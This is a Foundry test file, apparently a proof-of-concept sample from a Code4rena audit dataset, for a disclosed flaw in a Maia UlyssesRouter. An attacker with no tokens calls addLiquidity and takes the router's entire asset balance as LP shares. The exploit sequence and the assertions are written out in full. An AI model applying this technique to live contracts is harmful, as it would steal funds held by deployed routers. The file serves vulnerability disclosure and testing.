// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-05-maia__H30
// Bug: UlyssesRouter.addLiquidity passes msg.sender as receiver to ulysses.deposit without pulling tokens from msg.sender,
// while getUlyssesLP approves the pool to spend the router's own asset balance.
// Test: An unauthorized attacker calls addLiquidity with 0 token balance and drains the router's asset balance into attacker LP shares.
pragma solidity ^0.8.18;

import "forge-std/Test.sol";
import {UlyssesRouter, UlyssesFactory, UlyssesPool} from "../../contracts/code4rena/2023-05-maia/H30_BranchPort/UlyssesRouter.sol";

contract MockERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) {
            require(allowed >= amount, "ALLOWANCE");
            allowance[from][msg.sender] = allowed - amount;
        }
        require(balanceOf[from] >= amount, "BALANCE");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockUlyssesPool {
    address public asset;
    mapping(address => uint256) public balanceOf;

    constructor(address _asset) {
        asset = _asset;
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        require(MockERC20(asset).transferFrom(msg.sender, address(this), assets), "TRANSFER_FAIL");
        shares = assets;
        balanceOf[receiver] += shares;
    }
}

contract MockUlyssesFactory {
    mapping(uint256 => address) public pools;

    function setPool(uint256 id, address pool) external {
        pools[id] = pool;
    }
}

contract BranchPort_poc is Test {
    MockERC20 asset;
    MockUlyssesPool pool;
    MockUlyssesFactory factory;
    UlyssesRouter router;

    address attacker = makeAddr("attacker");

    function setUp() public {
        asset = new MockERC20();
        pool = new MockUlyssesPool(address(asset));
        factory = new MockUlyssesFactory();
        factory.setPool(1, address(pool));

        router = new UlyssesRouter(UlyssesFactory(address(factory)));
        // Fund router with tokens (e.g. stuck or in-transit tokens)
        asset.mint(address(router), 100e18);
    }

    function test_addLiquidity_stealsRouterAssets() public {
        assertEq(asset.balanceOf(attacker), 0);
        assertEq(asset.balanceOf(address(router)), 100e18);
        assertEq(pool.balanceOf(attacker), 0);

        vm.prank(attacker);
        uint256 shares = router.addLiquidity(100e18, 0, 1);

        assertEq(shares, 100e18);
        assertEq(asset.balanceOf(address(router)), 0);
        assertEq(asset.balanceOf(address(pool)), 100e18);
        assertEq(pool.balanceOf(attacker), 100e18);
    }
}
